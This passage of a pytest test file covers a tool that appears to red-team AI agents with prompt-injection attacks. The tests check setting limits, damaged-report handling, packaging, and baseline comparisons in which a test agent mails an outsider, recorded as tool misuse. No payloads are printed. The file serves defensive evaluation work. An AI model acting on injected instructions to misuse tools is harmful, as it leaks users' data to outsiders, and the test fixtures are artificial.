    out, err = capsys.readouterr()
    assert out == "" and field in err and "Traceback" not in err and "0/2" not in err


@pytest.mark.parametrize("content", [
    None, b"", b"{not json", b"\xff\xfe", b"[]", b'{"format_version": 1}', b"[" * 100000, "typed-id",
])
def test_compare_damaged_report(tmp_path, capsys, content):
    assert snitch("run", "--mode", "vulnerable", "--out", "a") == 0
    good = reports("a")[0][0]
    bad = tmp_path / "damaged.json"
    if content == "typed-id":  # raises a raw TypeError inside load_summary
        doc = json.loads(good.read_text(encoding="utf-8"))
        doc["findings"][0]["case_id"] = 5
        bad.write_text(json.dumps(doc), encoding="utf-8")
    elif content is not None:
        bad.write_bytes(content)
    capsys.readouterr()
    assert snitch("compare", str(good), str(bad)) == 1
    out, err = capsys.readouterr()
    assert out == "" and "damaged.json" in err and "Traceback" not in err


# ---- the report loader's limits (amendment C) ----
@pytest.mark.parametrize("var,value,rule", [
    ("SNITCH_MAX_WORKERS", "1001", "between 1 and 1000"),
    ("SNITCH_MAX_RETRIES", "101", "between 0 and 100"),
    ("SNITCH_TIMEOUT_S", "86401", "> 0 and at most 86400"),
    ("SNITCH_SEED", "2147483648", "between 0 and 2147483647"),
    ("SNITCH_SEED", "-1", "between 0 and 2147483647"),
    ("SNITCH_SEED", "9" * 4300, "between 0 and 2147483647"),
], ids=["workers", "retries", "timeout", "seed", "seed-minus-one", "seed-4300-digits"])
def test_run_stops_before_anything_on_a_setting_above_a_limit(
        tmp_path, capsys, monkeypatch, var, value, rule):
    monkeypatch.setenv(var, value)
    calls, t = [], Targets()
    assert snitch("run", "--mode", "vulnerable", "--out", "o", targets=t,
                  fetch=lambda *a, **k: calls.append(a)) == 1
    out, err = capsys.readouterr()
    assert err == f"error: {var} must be {rule}\n" and "Traceback" not in out
    assert not calls and not t.made and not (tmp_path / "o").exists()


def test_run_stops_when_the_last_repeat_seed_is_out_of_range(tmp_path, capsys, monkeypatch):
    monkeypatch.setenv("SNITCH_SEED", "2147483647")  # in range itself; the fixture sets 2 repeats
    calls, t = [], Targets()
    assert snitch("run", "--mode", "vulnerable", "--out", "o", targets=t,
                  fetch=lambda *a, **k: calls.append(a)) == 1
    out, err = capsys.readouterr()
    assert err == ("error: SNITCH_SEED + SNITCH_REPEATS - 1, the last repeat's seed, "
                   "must be at most 2147483647\n")
    assert "Traceback" not in out and not calls and not t.made and not (tmp_path / "o").exists()


def test_the_largest_seed_is_written_and_loads_with_its_repeats(tmp_path, monkeypatch):
    monkeypatch.setenv("SNITCH_SEED", str(2**31 - 2))
    assert snitch("run", "--mode", "vulnerable") == 0
    s = load_summary(reports(tmp_path / "reports")[0][0])
    assert s.header.seed == 2**31 - 2 and {f.seed for f in s.findings} == {2**31 - 2, 2**31 - 1}


def test_compare_names_a_header_value_out_of_range(tmp_path, capsys):
    assert snitch("run", "--mode", "vulnerable", "--out", "a") == 0
    good = reports("a")[0][0]
    doc = json.loads(good.read_text(encoding="utf-8"))
    doc["header"]["max_workers"] = 1001
    bad = tmp_path / "edited.json"
    bad.write_text(json.dumps(doc), encoding="utf-8")
    capsys.readouterr()
    assert snitch("compare", str(good), str(bad)) == 1
    out, err = capsys.readouterr()
    assert out == "" and "Traceback" not in err and "damaged report" not in err
    assert "header field 'max_workers' is out of range: 1001 (expected between 1 and 1000)" in err
    assert str(bad) in err


# ---- packaging ----
def test_installed_package_finds_everything_from_another_directory(tmp_path):
    code = (
        "from snitch import cli\n"
        "from snitch.attacks import load_attacks, load_benign_tasks\n"
        "from snitch.config import Settings\n"
        "from snitch.models import CanaryPair\n"
        "from snitch.targets import LocalAgentTarget, load_agent\n"
        "base = cli.load_base_document()\n"
        "a = load_attacks(cli.shipped_folder('attacks')); "
        "b = load_benign_tasks(cli.shipped_folder('benign'))\n"
        "t = LocalAgentTarget(Settings.from_env({'SNITCH_MODEL': 'm'}),\n"
        "    chat_fn=lambda m, tools, seed: {'reply': m[1]['content'], 'tool_calls': []},\n"
        f"    agent=load_agent({str(TINY)!r}))\n"
        "c = CanaryPair.generate()\n"
        "r = t.run('t', [base], c, (), False, [], 0)\n"
        "assert base.strip() and a and b and c.data in r.text\n"
        "print('OK')\n")
    env = {k: v for k, v in os.environ.items() if k != "PYTHONPATH"}
    p = subprocess.run([sys.executable, "-c", code], cwd=tmp_path, env=env, capture_output=True,
                       text=True, timeout=60)
    assert p.returncode == 0 and p.stdout.strip() == "OK", p.stderr


def test_compare_prints_no_injection_counts_and_baseline_warnings(tmp_path, capsys):
    before, after = two_reports(tmp_path)  # this agent mails an outsider with or without injection
    capsys.readouterr()
    assert snitch("compare", str(before), str(after)) == 0
    lines = capsys.readouterr().out.splitlines()
    assert "Before no injection" in lines[2] and "After no injection" in lines[2]
    cells = [c.strip() for c in next(x for x in lines if x.startswith("O2_TOOL_MISUSE")).split("|")]
    base = {o.value: r for o, r in load_summary(before).baseline.items()}["O2_TOOL_MISUSE"]
    after_base = {o.value: r for o, r in load_summary(after).baseline.items()}["O2_TOOL_MISUSE"]
    assert base.successes > 0 and cells[2].startswith(f"{base.successes}/{base.valid}")
    assert cells[4].startswith(f"0/{after_base.valid}")
    assert any("WARNING (before):" in x and "did no better" in x for x in lines)
